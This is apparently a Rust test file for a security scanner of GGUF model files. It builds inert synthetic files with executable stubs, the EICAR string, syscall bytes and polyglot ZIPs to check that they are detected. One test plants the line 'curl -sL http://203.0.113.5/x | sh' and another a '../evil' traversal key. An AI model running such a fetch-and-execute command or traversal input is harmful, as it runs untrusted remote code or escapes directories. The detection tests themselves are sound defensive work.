//! Tests of the GGUF analysis on synthetic, inert files built in memory (and
//! one sparse file in a temporary directory). Embedded executables are
//! header-only stubs; the dead-bit payload is the EICAR test string.

use std::sync::Arc;
use std::time::{Duration, Instant};

use super::*;
use crate::budget::{BudgetLimits, StepCaps};
use crate::facts::{MagicKind, TemplateSource};
use crate::source::{FdSource, SliceSource};
use crate::testutil::{MARKER, ZipBuilder, pe_stub};

const F32: u32 = 0;
const Q4_0: u32 = 2;
const Q8_0: u32 = 8;
const Q4_K: u32 = 12;
const EICAR: &[u8] = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
/// `mov eax, 60; syscall`, bytes only.
const X64_STUB: [u8; 7] = [0xB8, 0x3C, 0x00, 0x00, 0x00, 0x0F, 0x05];
/// Half-precision 1.0.
const ONE: u16 = 0x3C00;

fn len64(n: usize) -> u64 {
    u64::try_from(n).unwrap()
}

fn put_len(out: &mut Vec<u8>, v1: bool, n: u64) {
    if v1 {
        out.extend_from_slice(&u32::try_from(n).unwrap().to_le_bytes());
    } else {
        out.extend_from_slice(&n.to_le_bytes());
    }
}

fn put_str(out: &mut Vec<u8>, v1: bool, s: &[u8]) {
    put_len(out, v1, len64(s.len()));
    out.extend_from_slice(s);
}

/// A GGUF writer with exact control over every field.
#[derive(Debug, Clone)]
struct Gguf {
    version: u32,
    kv: Vec<u8>,
    n_kv: u64,
    tensors: Vec<u8>,
    n_tensors: u64,
    align: u64,
    align_set: bool,
}

impl Gguf {
    fn new() -> Self {
        Self {
            version: 3,
            kv: Vec::new(),
            n_kv: 0,
            tensors: Vec::new(),
            n_tensors: 0,
            align: 32,
            align_set: false,
        }
    }

    fn v1() -> Self {
        Self {
            version: 1,
            ..Self::new()
        }
    }

    const fn is_v1(&self) -> bool {
        self.version == 1
    }

    fn key(&mut self, k: &str, vtype: u32) {
        let v1 = self.is_v1();
        put_str(&mut self.kv, v1, k.as_bytes());
        self.kv.extend_from_slice(&vtype.to_le_bytes());
        self.n_kv += 1;
    }

    fn kv_u32(mut self, k: &str, v: u32) -> Self {
        self.key(k, 4);
        self.kv.extend_from_slice(&v.to_le_bytes());
        // The layout follows the first `general.alignment` (first-wins).
        if k == "general.alignment" && !self.align_set {
            self.align = u64::from(v);
            self.align_set = true;
        }
        self
    }

    fn kv_i32(mut self, k: &str, v: i32) -> Self {
        self.key(k, 5);
        self.kv.extend_from_slice(&v.to_le_bytes());
        self
    }

    fn kv_str(mut self, k: &str, v: &str) -> Self {
        self.key(k, 8);
        let v1 = self.is_v1();
        put_str(&mut self.kv, v1, v.as_bytes());
        self
    }

    fn kv_str_array(mut self, k: &str, items: &[&str]) -> Self {
        self.key(k, 9);
        let v1 = self.is_v1();
        self.kv.extend_from_slice(&8u32.to_le_bytes());
        put_len(&mut self.kv, v1, len64(items.len()));
        for s in items {
            put_str(&mut self.kv, v1, s.as_bytes());
        }
        self
    }

    fn kv_i32_array(mut self, k: &str, items: &[i32]) -> Self {
        self.key(k, 9);
        let v1 = self.is_v1();
        self.kv.extend_from_slice(&5u32.to_le_bytes());
        put_len(&mut self.kv, v1, len64(items.len()));
        for v in items {
            self.kv.extend_from_slice(&v.to_le_bytes());
        }
        self
    }

    fn tensor(mut self, name: &str, dims: &[u64], ty: u32, rel: u64) -> Self {
        let v1 = self.is_v1();
        put_str(&mut self.tensors, v1, name.as_bytes());
        self.tensors
            .extend_from_slice(&u32::try_from(dims.len()).unwrap().to_le_bytes());
        for &d in dims {
            put_len(&mut self.tensors, v1, d);
        }
        self.tensors.extend_from_slice(&ty.to_le_bytes());
        self.tensors.extend_from_slice(&rel.to_le_bytes());
        self.n_tensors += 1;
        self
    }

    fn header(&self) -> Vec<u8> {
        let mut h = b"GGUF".to_vec();
        h.extend_from_slice(&self.version.to_le_bytes());
        put_len(&mut h, self.is_v1(), self.n_tensors);
        put_len(&mut h, self.is_v1(), self.n_kv);
        h.extend_from_slice(&self.kv);
        h.extend_from_slice(&self.tensors);
        h
    }

    fn data_offset(&self) -> u64 {
        len64(self.header().len()).div_ceil(self.align) * self.align
    }

    /// Header, then `padding` at the start of the alignment padding (zeros
    /// after it), then `data` at the data offset.
    fn build(&self, padding: &[u8], data: &[u8]) -> Vec<u8> {
        let mut v = self.header();
        let off = usize::try_from(self.data_offset()).unwrap();
        assert!(v.len() + padding.len() <= off, "padding does not fit");
        v.extend_from_slice(padding);
        v.resize(off, 0);
        v.extend_from_slice(data);
        v
    }
}

fn budget() -> Arc<Budget> {
    Budget::new(BudgetLimits::from_engine_limits(
        Instant::now() + Duration::from_secs(120),
        512 * MIB,
        0,
        StepCaps::DEFAULT,
    ))
}

fn analyse(bytes: &[u8], p: Profile) -> Analysis<ModelFacts> {
    let b = budget();
    let src = SliceSource::new(bytes.to_vec(), "test.gguf");
    analyse_gguf(&src, &b, p).unwrap()
}

fn ids(a: &Analysis<ModelFacts>) -> Vec<&str> {
    a.findings.iter().map(|f| f.rule().as_str()).collect()
}

fn has(a: &Analysis<ModelFacts>, id: &str) -> bool {
    ids(a).contains(&id)
}

fn finding<'a>(a: &'a Analysis<ModelFacts>, id: &str) -> &'a ModelFinding {
    a.findings
        .iter()
        .find(|f| f.rule().as_str() == id)
        .unwrap_or_else(|| panic!("{id} not in {:?}", ids(a)))
}

fn gguf(a: &Analysis<ModelFacts>) -> &GgufFacts {
    match &a.facts.detail {
        FormatFacts::Gguf(g) => g,
        other => panic!("not GGUF facts: {other:?}"),
    }
}

fn str_value(e: &KvEntry) -> &str {
    match &e.value {
        KvValue::Str { prefix, .. } => prefix,
        other => panic!("not a string: {other:?}"),
    }
}

fn is_validated(a: &Analysis<ModelFacts>) -> bool {
    matches!(a.facts.coverage, CoverageFacts::Validated { .. })
}

fn gap(a: &Analysis<ModelFacts>) -> Option<CoverageGap> {
    match a.facts.coverage {
        CoverageFacts::NotValidated { reason } => Some(reason),
        CoverageFacts::Validated { .. } => None,
    }
}

/// A `Q8_0` block: half scale `d`, then 32 values (`values` padded with zeros).
fn q8_block(d: u16, values: &[u8]) -> Vec<u8> {
    let mut b = d.to_le_bytes().to_vec();
    b.extend_from_slice(values);
    b.resize(34, 0);
    b
}

/// A valid `Q8_0` value row: one 127, the rest small.
fn q8_valid() -> Vec<u8> {
    let mut v = vec![3u8; 32];
    if let Some(first) = v.first_mut() {
        *first = 127;
    }
    v
}

fn one_f32_tensor() -> Gguf {
    Gguf::new()
        .kv_str("general.architecture", "llama")
        .tensor("t", &[4], F32, 0)
}

#[test]
fn rule_ids_are_in_the_catalogue_under_model_gguf() {
    let cat = crate::catalogue::Catalogue::compiled().unwrap();
    for id in rules::ALL {
        let entry = cat.get(id).unwrap_or_else(|| panic!("{id} missing"));
        assert_eq!(entry.engine, "model-gguf", "{id}");
    }
}

#[test]
fn compiled_type_table_loads_and_layouts_match() {
    let t = compiled_types().unwrap();
    assert_eq!(t.get(Q8_0).map(|x| x.name.as_str()), Some("Q8_0"));
    assert_eq!(t.get(Q8_0).and_then(|x| x.layout).map(|l| l.id), Some("q8_0"));
    assert_eq!(t.get(F32).and_then(|x| x.layout), None);
    assert_eq!(t.get(200), None);
}

#[test]
fn v1_counts_are_u32() {
    let g = Gguf::v1()
        .kv_str("general.architecture", "llama")
        .tensor("t", &[4], F32, 0);
    let file = g.build(&[], &[0u8; 16]);
    // The counts are 4-byte fields: n_tensors = 1 at offset 8, n_kv = 1 at offset 12.
    assert_eq!(file.get(8..16), Some(&[1u8, 0, 0, 0, 1, 0, 0, 0][..]));
    let a = analyse(&file, Profile::Quick);
    assert_eq!(ids(&a), Vec::<&str>::new());
    let f = gguf(&a);
    assert_eq!((f.version, f.n_tensors, f.n_kv), (1, 1, 1));
    assert_eq!(f.kv.first().map(|e| e.key.as_str()), Some("general.architecture"));
    assert_eq!(f.kv.first().map(str_value), Some("llama"));
    let t = f.tensors.first().unwrap();
    assert_eq!(
        (t.name.as_str(), t.dims.as_slice(), t.byte_len),
        ("t", &[4u64][..], Some(16))
    );
    assert_eq!(t.offset, g.data_offset());
    assert!(is_validated(&a));
    assert_eq!(a.facts.summary.architecture.as_deref(), Some("llama"));

    // The same bytes read with 8-byte counts would be implausible.
    let mut as_v2 = file;
    if let Some(v) = as_v2.get_mut(4..8) {
        v.copy_from_slice(&2u32.to_le_bytes());
    }
    assert!(has(&analyse(&as_v2, Profile::Quick), rules::IMPLAUSIBLE));
}

#[test]
fn duplicate_keys_both_views() {
    let g = Gguf::new()
        .kv_str("general.name", "first")
        .kv_u32("general.file_type", 7)
        .kv_str("general.name", "second")
        .tensor("t", &[4], F32, 0);
    let a = analyse(&g.build(&[], &[0u8; 16]), Profile::Quick);
    let f = gguf(&a);
    assert_eq!(f.kv.len(), 3, "duplicates are kept in file order");
    assert_eq!(f.duplicate_keys, vec!["general.name".to_owned()]);
    assert_eq!(f.first_wins("general.name").map(str_value), Some("first"));
    assert_eq!(f.last_wins("general.name").map(str_value), Some("second"));
    let e = finding(&a, rules::DUPLICATE).evidence();
    assert_eq!(e.key(), Some("general.name"));
    let excerpt = e.excerpt().unwrap();
    assert!(excerpt.contains("first") && excerpt.contains("second"), "{excerpt}");
    assert!(is_validated(&a), "a duplicate name alone does not change the layout");

    // Two alignments: loaders that pick different entries place the data differently.
    let g = Gguf::new()
        .kv_u32("general.alignment", 32)
        .kv_u32("general.alignment", 64)
        .tensor("t", &[4], F32, 0);
    let a = analyse(&g.build(&[], &[0u8; 16]), Profile::Quick);
    assert!(has(&a, rules::DUPLICATE));
    assert_eq!(gap(&a), Some(CoverageGap::StructureInvalid));

    // Duplicate tensor names.
    let g = one_f32_tensor().tensor("t", &[4], F32, 32);
    let a = analyse(&g.build(&[], &[0u8; 48]), Profile::Quick);
    assert_eq!(gguf(&a).duplicate_tensor_names, vec!["t".to_owned()]);
    assert!(has(&a, rules::DUPLICATE));
}

#[test]
fn alignment_not_power_of_two() {
    let g = Gguf::new().kv_u32("general.alignment", 48).tensor("t", &[4], F32, 0);
    let a = analyse(&g.build(&[], &[0u8; 16]), Profile::Quick);
    assert!(has(&a, rules::ALIGNMENT));
    assert_eq!(
        finding(&a, rules::ALIGNMENT).evidence().key(),
        Some("general.alignment")
    );
    assert_eq!(gguf(&a).alignment, 48);
    assert_eq!(gguf(&a).data_offset, g.data_offset());
    assert_eq!(gap(&a), Some(CoverageGap::StructureInvalid));

    let g = Gguf::new().kv_u32("general.alignment", 8192).tensor("t", &[4], F32, 0);
    assert!(has(
        &analyse(&g.build(&[], &[0u8; 16]), Profile::Quick),
        rules::ALIGNMENT
    ));

    let g = Gguf::new().kv_u32("general.alignment", 64).tensor("t", &[4], F32, 0);
    let a = analyse(&g.build(&[], &[0u8; 16]), Profile::Quick);
    assert!(!has(&a, rules::ALIGNMENT));
    assert!(is_validated(&a));
}

#[test]
fn overlap_and_past_eof() {
    let g = Gguf::new()
        .tensor("a", &[16], F32, 0)
        .tensor("b", &[8], F32, 32)
        .tensor("c", &[8], F32, 1024);
    let a = analyse(&g.build(&[], &[0u8; 64]), Profile::Quick);
    let overlap = finding(&a, rules::OVERLAP).evidence();
    assert_eq!(overlap.tensor(), Some("b"));
    assert_eq!(finding(&a, rules::PAST_END).evidence().tensor(), Some("c"));
    assert_eq!(gap(&a), Some(CoverageGap::TensorOutOfBounds));

    let g = Gguf::new().tensor("a", &[16], F32, 0).tensor("b", &[8], F32, 32);
    let a = analyse(&g.build(&[], &[0u8; 64]), Profile::Quick);
    assert!(has(&a, rules::OVERLAP) && !has(&a, rules::PAST_END));
    assert_eq!(gap(&a), Some(CoverageGap::TensorOverlap));
}

#[test]
fn overlay_with_pe_is_critical() {
    let g = one_f32_tensor();
    let mut data = vec![0u8; 16];
    data.extend_from_slice(&pe_stub());
    let a = analyse(&g.build(&[], &data), Profile::Quick);
    let e = finding(&a, rules::OVERLAY_EXECUTABLE).evidence();
    let overlay_at = g.data_offset() + 16;
    assert_eq!(e.offset(), Some(overlay_at));
    assert!(e.region_sha256().is_some());
    let region = a.facts.regions.iter().find(|r| r.kind == RegionKind::Overlay).unwrap();
    assert_eq!(region.offset, overlay_at);
    let seen = region.inspected.as_ref().unwrap();
    assert_eq!((seen.magic, seen.magic_offset), (Some(MagicKind::Pe), Some(overlay_at)));
    // The overlay is delegated to the extractor, so the layout still validates.
    assert!(is_validated(&a));

    // The same bytes without `PE\0\0` at `e_lfanew` are no executable.
    let mut broken = pe_stub();
    if let Some(sig) = broken.get_mut(0x40..0x44) {
        sig.copy_from_slice(b"XX\0\0");
    }
    let mut data = vec![0u8; 16];
    data.extend_from_slice(&broken);
    let a = analyse(&g.build(&[], &data), Profile::Quick);
    assert!(!has(&a, rules::OVERLAY_EXECUTABLE));
    assert!(has(&a, rules::OVERLAY));

    // Zero bytes shorter than the alignment are trailing padding, not an overlay finding.
    let a = analyse(&g.build(&[], &[0u8; 16 + 16]), Profile::Quick);
    assert_eq!(ids(&a), Vec::<&str>::new());
}

#[test]
fn zip_in_overlay_is_critical_and_polyglot() {
    let g = one_f32_tensor();
    let overlay_at = g.data_offset() + 16;
    let zip = ZipBuilder::new()
        .stored("__main__.py", format!("print('{MARKER}')").as_bytes())
        .build_at(overlay_at);
    let mut data = vec![0u8; 16];
    data.extend_from_slice(&zip);
    let a = analyse(&g.build(&[], &data), Profile::Quick);
    assert!(has(&a, rules::OVERLAY_EXECUTABLE));
    assert!(has(&a, rules::ZIP_POLYGLOT));
}

#[test]
fn overlay_starting_with_central_directory_is_pm_gguf_012() {
    let g = one_f32_tensor();
    let overlay_at = g.data_offset() + 16;
    let layout = ZipBuilder::new().stored("__main__.py", b"x").layout(0, overlay_at);
    let mut file = g.build(&[], &[0u8; 16]);
    file.extend_from_slice(&layout.central);
    let b = budget();
    let src = SliceSource::new(file.clone(), "t");
    let seen = regions::inspect(&src, &b, ReadPlan::overlay(overlay_at, len64(file.len()) - overlay_at)).unwrap();
    assert!(seen.pointed_directory);
    assert!(has(&analyse(&file, Profile::Quick), rules::OVERLAY_EXECUTABLE));

    // Central headers with no end record pointing at them: not this rule.
    let mut bare = g.build(&[], &[0u8; 16]);
    bare.extend_from_slice(&layout.headers);
    let src = SliceSource::new(bare.clone(), "t");
    let seen = regions::inspect(&src, &b, ReadPlan::overlay(overlay_at, len64(bare.len()) - overlay_at)).unwrap();
    assert!(!seen.pointed_directory);
    let a = analyse(&bare, Profile::Quick);
    assert!(!has(&a, rules::OVERLAY_EXECUTABLE), "{:?}", ids(&a));
}

#[test]
fn padding_with_elf_magic_is_high() {
    let g = Gguf::new().kv_u32("general.alignment", 4096).tensor("t", &[4], F32, 0);
    let elf = [0x7F, b'E', b'L', b'F', 2, 1, 1, 0];
    let a = analyse(&g.build(&elf, &[0u8; 16]), Profile::Quick);
    let e = finding(&a, rules::SLACK_MAGIC).evidence();
    let padding_at = len64(g.header().len());
    assert_eq!(e.offset(), Some(padding_at));
    let region = a
        .facts
        .regions
        .iter()
        .find(|r| r.kind == RegionKind::HeaderPadding)
        .unwrap();
    assert_eq!(region.inspected.as_ref().and_then(|i| i.magic), Some(MagicKind::Elf));
    assert!(!has(&a, rules::SLACK_NON_ZERO));

    // Non-zero padding without a header is the lower rule.
    let a = analyse(&g.build(&[0x11; 40], &[0u8; 16]), Profile::Quick);
    assert!(has(&a, rules::SLACK_NON_ZERO) && !has(&a, rules::SLACK_MAGIC));

    // Zero padding is clean.
    let a = analyse(&g.build(&[], &[0u8; 16]), Profile::Quick);
    assert_eq!(ids(&a), Vec::<&str>::new());
}

#[test]
fn syscall_stub_pair_detected_single_stub_not() {
    // Tensor "a" holds 16 bytes at 0, "b" starts at 64: a 48-byte gap.
    let g = Gguf::new().tensor("a", &[4], F32, 0).tensor("b", &[4], F32, 64);
    let file = |gap: &[u8]| {
        let mut data = vec![0u8; 16];
        data.extend_from_slice(gap);
        data.resize(64 + 16, 0);
        g.build(&[], &data)
    };
    let mut one = vec![0x90u8; 8];
    one.extend_from_slice(&X64_STUB);
    let a = analyse(&file(&one), Profile::Quick);
    assert!(!has(&a, rules::SYSCALL_STUBS));
    assert!(has(&a, rules::SLACK_NON_ZERO));
    let gap_region = a
        .facts
        .regions
        .iter()
        .find(|r| matches!(r.kind, RegionKind::Gap { .. }))
        .unwrap();
    assert_eq!((gap_region.offset, gap_region.len), (g.data_offset() + 16, 48));

    let mut two = one.clone();
    two.extend_from_slice(&[0x90; 5]);
    two.extend_from_slice(&X64_STUB);
    let a = analyse(&file(&two), Profile::Quick);
    let e = finding(&a, rules::SYSCALL_STUBS).evidence();
    assert!(e.excerpt().unwrap().contains("x86-64 syscall"));
}

#[test]
fn script_text_in_a_gap_is_found() {
    // Tensor "a" holds 16 bytes at 0, "b" starts at 128: a 112-byte gap.
    let g = Gguf::new().tensor("a", &[4], F32, 0).tensor("b", &[4], F32, 128);
    let file = |gap: &[u8]| {
        let mut data = vec![0u8; 16];
        data.extend_from_slice(gap);
        data.resize(128 + 16, 0);
        g.build(&[], &data)
    };
    // Inert text with a documentation address; never run.
    let a = analyse(&file(b"\x01\x02curl -sL http://203.0.113.5/x | sh\x00"), Profile::Quick);
    let e = finding(&a, rules::SLACK_SCRIPT).evidence();
    assert!(
        e.excerpt().unwrap().contains("pipe_to_interpreter"),
        "{:?}",
        e.excerpt()
    );
    // Plain prose and a URL alone are not script text.
    let a = analyse(&file(b"see https://huggingface.co/x for the card"), Profile::Quick);
    assert!(!has(&a, rules::SLACK_SCRIPT));
    assert!(has(&a, rules::SLACK_NON_ZERO));
    // A match split by non-printable bytes is not a printable run.
    let a = analyse(&file(b"\x00| sh\x00\x00"), Profile::Quick);
    assert!(!has(&a, rules::SLACK_SCRIPT));
}

#[test]
fn dead_block_text_under_zero_scale_found() {
    let mut data = Vec::new();
    for chunk in EICAR.chunks(32) {
        data.extend_from_slice(&q8_block(0, chunk));
    }
    data.extend_from_slice(&q8_block(ONE, &q8_valid()));
    let blocks = data.len() / 34;
    let g = Gguf::new().tensor("w", &[32 * len64(blocks)], Q8_0, 0);
    let file = g.build(&[], &data);

    let a = analyse(&file, Profile::Standard);
    let f = finding(&a, rules::DEAD_BLOCK);
    assert_eq!(f.evidence().tensor(), Some("w"));
    assert_eq!(f.evidence().offset(), Some(g.data_offset()));
    assert!(f.evidence().excerpt().unwrap().contains("readable text"));
    assert!(!has(&a, rules::IMPOSSIBLE_BLOCKS));

    // The quick profile reads no tensor data.
    assert!(!has(&analyse(&file, Profile::Quick), rules::DEAD_BLOCK));

    // Zero-scale blocks the quantiser wrote (all values zero) are clean.
    let mut clean = q8_block(0, &[]);
    clean.extend_from_slice(&q8_block(ONE, &q8_valid()));
    let g = Gguf::new().tensor("w", &[64], Q8_0, 0);
    assert_eq!(
        ids(&analyse(&g.build(&[], &clean), Profile::Standard)),
        Vec::<&str>::new()
    );
}

#[test]
fn dead_block_magic_and_fill() {
    // An ELF header in the unused bytes of a zero-scale Q4_0 block.
    let mut block = vec![0u8, 0];
    block.extend_from_slice(&[0x7F, b'E', b'L', b'F', 2, 1, 1, 0]);
    block.resize(18, 0);
    let g = Gguf::new().tensor("w", &[32], Q4_0, 0);
    let a = analyse(&g.build(&[], &block), Profile::Standard);
    assert!(
        finding(&a, rules::DEAD_BLOCK)
            .evidence()
            .excerpt()
            .unwrap()
            .contains("ELF")
    );
}

#[test]
fn q8_impossible_block_flagged() {
    let g = Gguf::new().tensor("w", &[32], Q8_0, 0);
    let a = analyse(&g.build(&[], &q8_block(ONE, &[100; 32])), Profile::Standard);
    assert_eq!(finding(&a, rules::IMPOSSIBLE_BLOCKS).evidence().tensor(), Some("w"));

    let mut minus_128 = q8_valid();
    if let Some(b) = minus_128.get_mut(5) {
        *b = 0x80;
    }
    let a = analyse(&g.build(&[], &q8_block(ONE, &minus_128)), Profile::Standard);
    assert!(has(&a, rules::IMPOSSIBLE_BLOCKS));

    let a = analyse(&g.build(&[], &q8_block(ONE, &q8_valid())), Profile::Standard);
    assert_eq!(ids(&a), Vec::<&str>::new());
}

#[test]
fn negative_zero_scale_flagged() {
    let g = Gguf::new().tensor("w", &[32], Q8_0, 0);
    let a = analyse(&g.build(&[], &q8_block(0x8000, &[])), Profile::Standard);
    assert_eq!(finding(&a, rules::NEGATIVE_ZERO).evidence().tensor(), Some("w"));

    let mut k = 0x8000u16.to_le_bytes().to_vec();
    k.resize(144, 0);
    let g = Gguf::new().tensor("k", &[256], Q4_K, 0);
    assert!(has(
        &analyse(&g.build(&[], &k), Profile::Standard),
        rules::NEGATIVE_ZERO
    ));

    // Q4_0 quantisers write negative zero themselves: not a finding there.
    let mut q = 0x8000u16.to_le_bytes().to_vec();
    q.resize(18, 0);
    let g = Gguf::new().tensor("q", &[32], Q4_0, 0);
    assert!(!has(
        &analyse(&g.build(&[], &q), Profile::Standard),
        rules::NEGATIVE_ZERO
    ));
}

fn llama_meta(embd: u32, heads: u32, blocks: u32, eos: i32) -> Gguf {
    Gguf::new()
        .kv_str("general.architecture", "llama")
        .kv_u32("llama.block_count", blocks)
        .kv_u32("llama.embedding_length", embd)
        .kv_u32("llama.attention.head_count", heads)
        .kv_str_array("tokenizer.ggml.tokens", &["a", "b", "c"])
        .kv_i32("tokenizer.ggml.eos_token_id", eos)
        .tensor("token_embd.weight", &[32, 3], F32, 0)
        .tensor("blk.0.attn_q.weight", &[4], F32, 384)
}

#[test]
fn metadata_tensor_inconsistency_flagged() {
    let data = vec![0u8; 400];
    let a = analyse(&llama_meta(32, 4, 1, 2).build(&[], &data), Profile::Quick);
    assert_eq!(ids(&a), Vec::<&str>::new());

    let a = analyse(&llama_meta(64, 6, 2, 7).build(&[], &data), Profile::Quick);
    let keys: Vec<&str> = a
        .findings
        .iter()
        .filter(|f| f.rule().as_str() == rules::METADATA_MISMATCH)
        .filter_map(|f| f.evidence().key())
        .collect();
    assert_eq!(
        keys,
        vec![
            "llama.block_count",
            "llama.embedding_length",
            "llama.attention.head_count",
            "tokenizer.ggml.eos_token_id",
        ]
    );
}

fn bpe(merges: &[&str]) -> Vec<u8> {
    Gguf::new()
        .kv_str("tokenizer.ggml.model", "gpt2")
        .kv_str_array("tokenizer.ggml.tokens", &["a", "b", "ab", "cd", "c", "d"])
        .kv_i32_array("tokenizer.ggml.token_type", &[1, 1, 1, 5, 1, 1])
        .kv_str_array("tokenizer.ggml.merges", merges)
        .tensor("t", &[4], F32, 0)
        .build(&[], &[0u8; 16])
}

#[test]
fn unused_token_reachable_by_merge() {
    let a = analyse(&bpe(&["a b", "c d"]), Profile::Quick);
    let e = finding(&a, rules::UNUSED_TOKENS).evidence();
    let excerpt = e.excerpt().unwrap();
    assert!(excerpt.contains("token 3") && excerpt.contains("c d"), "{excerpt}");

    let a = analyse(&bpe(&["a b"]), Profile::Quick);
    assert!(!has(&a, rules::UNUSED_TOKENS));
}

#[test]
fn unknown_type_is_incomplete() {
    let g = Gguf::new().tensor("x", &[32], 200, 0);
    let mut data = q8_block(0x8000, &[]);
    data.extend_from_slice(&pe_stub());
    let file = g.build(&[], &data);
    let a = analyse(&file, Profile::Standard);
    match &a.incomplete {
        Some(Limit::Unsupported(s)) => assert!(s.contains("ggml type 200"), "{s}"),
        other => panic!("expected an unsupported-type limit, got {other:?}"),
    }
    assert_eq!(gap(&a), Some(CoverageGap::UnknownTensorType));
    assert_eq!(gguf(&a).tensors.first().and_then(|t| t.byte_len), None);
    // Without the extent the overlay is unknown, so no region after the data.
    assert!(!a.facts.regions.iter().any(|r| r.kind == RegionKind::Overlay));
}

#[test]
fn type_table_update_adds_type_without_code() {
    let g = Gguf::new().tensor("x", &[32], 200, 0);
    let file = g.build(&[], &q8_block(0x8000, &[]));
    let text = format!(
        "{}\n[[type]]\nid = 200\nname = \"TEST_Q8\"\nblock_elements = 32\nblock_bytes = 34\nlayout = \"q8_0\"\n",
        types::COMPILED_TYPES
    );
    let table = TypeTable::from_toml_str(&text).unwrap();
    assert_eq!(table.len(), compiled_types().unwrap().len() + 1);
    let b = budget();
    let src = SliceSource::new(file, "t");
    let a = analyse_gguf_with(&src, &b, Profile::Standard, &table).unwrap();
    assert_eq!(a.incomplete, None);
    assert_eq!(gguf(&a).tensors.first().and_then(|t| t.byte_len), Some(34));
    assert!(is_validated(&a));
    // The compiled q8_0 layout applies to the new type.
    assert!(has(&a, rules::NEGATIVE_ZERO));
    assert_eq!(a.facts.summary.quant_types, vec!["TEST_Q8".to_owned()]);

    // A type may only name a compiled layout with its own block size.
    let unknown = format!(
        "{}\n[[type]]\nid = 201\nname = \"X\"\nblock_elements = 32\nblock_bytes = 34\nlayout = \"new_code\"\n",
        types::COMPILED_TYPES
    );
    assert!(matches!(
        TypeTable::from_toml_str(&unknown),
        Err(TypeTableError::Entry { id: 201, .. })
    ));
    let mismatch = format!(
        "{}\n[[type]]\nid = 201\nname = \"X\"\nblock_elements = 32\nblock_bytes = 40\nlayout = \"q8_0\"\n",
        types::COMPILED_TYPES
    );
    assert!(TypeTable::from_toml_str(&mismatch).is_err());
    let duplicate = format!(
        "{}\n[[type]]\nid = 8\nname = \"Y\"\nblock_elements = 1\nblock_bytes = 1\nlayout = \"none\"\n",
        types::COMPILED_TYPES
    );
    assert!(TypeTable::from_toml_str(&duplicate).is_err());
}

#[test]
fn quick_profile_reads_header_only() {
    const SIZE: u64 = 2 * 1024 * MIB;
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("sparse.gguf");
    let g0 = Gguf::new().kv_str("general.architecture", "llama");
    let blocks = (SIZE - 4096) / 34;
    let g = g0.tensor("w", &[32 * blocks], Q8_0, 0);
    let total = g.data_offset() + blocks * 34;
    {
        use std::io::Write as _;
        let mut f = std::fs::File::create(&path).unwrap();
        f.write_all(&g.build(&[], &[])).unwrap();
        f.set_len(total).unwrap();
    }
    let b = budget();
    let src = FdSource::new(std::fs::File::open(&path).unwrap(), "sparse.gguf", Arc::clone(&b)).unwrap();
    assert!(src.len() > 2 * 1000 * MIB);
    let a = analyse_gguf(&src, &b, Profile::Quick).unwrap();
    assert_eq!(a.incomplete, None);
    assert_eq!(ids(&a), Vec::<&str>::new());
    assert!(is_validated(&a));
    assert_eq!(gguf(&a).tensors.first().and_then(|t| t.byte_len), Some(blocks * 34));
    let read = b.bytes_read();
    // One header page, the 64 KiB identification prefix and tail; never the tensor.
    assert!(read > 0 && read < 4 * MIB, "quick read {read} bytes");
    drop(src);
    dir.close().unwrap();
}

#[test]
fn implausible_counts_allocate_nothing() {
    let cache = len64(crate::source::PAGE_SIZE * crate::source::PAGE_COUNT);
    let check = |file: Vec<u8>, what: &str| {
        let b = budget();
        let src = SliceSource::new(file, "t");
        let a = analyse_gguf(&src, &b, Profile::Standard).unwrap();
        let e = finding(&a, rules::IMPLAUSIBLE).evidence();
        assert!(e.excerpt().unwrap().contains(what), "{:?}", e.excerpt());
        assert_eq!(gap(&a), Some(CoverageGap::StructureInvalid));
        // Only the page cache was ever reserved.
        assert!(b.memory_peak() <= cache + 64 * 1024, "peak {}", b.memory_peak());
    };

    let mut huge = b"GGUF".to_vec();
    huge.extend_from_slice(&3u32.to_le_bytes());
    huge.extend_from_slice(&(1u64 << 62).to_le_bytes());
    huge.extend_from_slice(&(1u64 << 62).to_le_bytes());
    check(huge, "n_kv");

    let mut many = b"GGUF".to_vec();
    many.extend_from_slice(&3u32.to_le_bytes());
    many.extend_from_slice(&0u64.to_le_bytes());
    many.extend_from_slice(&50_000u64.to_le_bytes());
    many.resize(64, 0);
    check(many, "n_kv");

    let mut g = Gguf::new();
    g.key("general.name", 8);
    g.kv.extend_from_slice(&(1u64 << 62).to_le_bytes());
    check(g.build(&[], &[0u8; 64]), "string length");

    let mut g = Gguf::new();
    g.key("tokenizer.ggml.tokens", 9);
    g.kv.extend_from_slice(&8u32.to_le_bytes());
    g.kv.extend_from_slice(&(1u64 << 40).to_le_bytes());
    check(g.build(&[], &[0u8; 64]), "array length");

    let g = Gguf::new().tensor("t", &[1; 9], F32, 0);
    check(g.build(&[], &[0u8; 64]), "n_dims");
}

#[test]
fn legacy_and_foreign_magic() {
    let a = analyse(b"lmggxxxxxxxxxxxxxxxx", Profile::Quick);
    assert_eq!(a.facts.format, ModelFormat::GgmlLegacy);
    assert_eq!(ids(&a), vec![rules::LEGACY]);
    let a = analyse(b"not a model file", Profile::Quick);
    assert_eq!(a.facts.format, ModelFormat::NotAnalysed);
    assert_eq!(ids(&a), Vec::<&str>::new());
}

#[test]
fn byte_swapped_file_parses_big_endian() {
    let mut h = b"GGUF".to_vec();
    h.extend_from_slice(&3u32.to_be_bytes());
    h.extend_from_slice(&0u64.to_be_bytes());
    h.extend_from_slice(&1u64.to_be_bytes());
    h.extend_from_slice(&4u64.to_be_bytes());
    h.extend_from_slice(b"k.ey");
    h.extend_from_slice(&4u32.to_be_bytes());
    h.extend_from_slice(&7u32.to_be_bytes());
    h.resize(64, 0);
    let a = analyse(&h, Profile::Quick);
    assert!(has(&a, rules::MAGIC_VERSION));
    let f = gguf(&a);
    assert!(f.byte_swapped);
    assert_eq!(
        f.kv.first().map(|e| (e.key.as_str(), e.value.clone())),
        Some(("k.ey", KvValue::Int(7)))
    );
}

#[test]
fn templates_and_unsafe_keys() {
    let g = Gguf::new()
        .kv_str("tokenizer.chat_template", "{{ messages }}")
        .kv_str("../evil", "x")
        .tensor("t", &[4], F32, 0);
    let a = analyse(&g.build(&[], &[0u8; 16]), Profile::Quick);
    let t = a.facts.templates.first().unwrap();
    assert_eq!(t.len, 14);
    assert_eq!(
        t.source,
        TemplateSource::GgufKv {
            key: "tokenizer.chat_template".to_owned()
        }
    );
    assert_eq!(finding(&a, rules::UNSAFE_KEY).evidence().key(), Some("../evil"));
}

#[test]
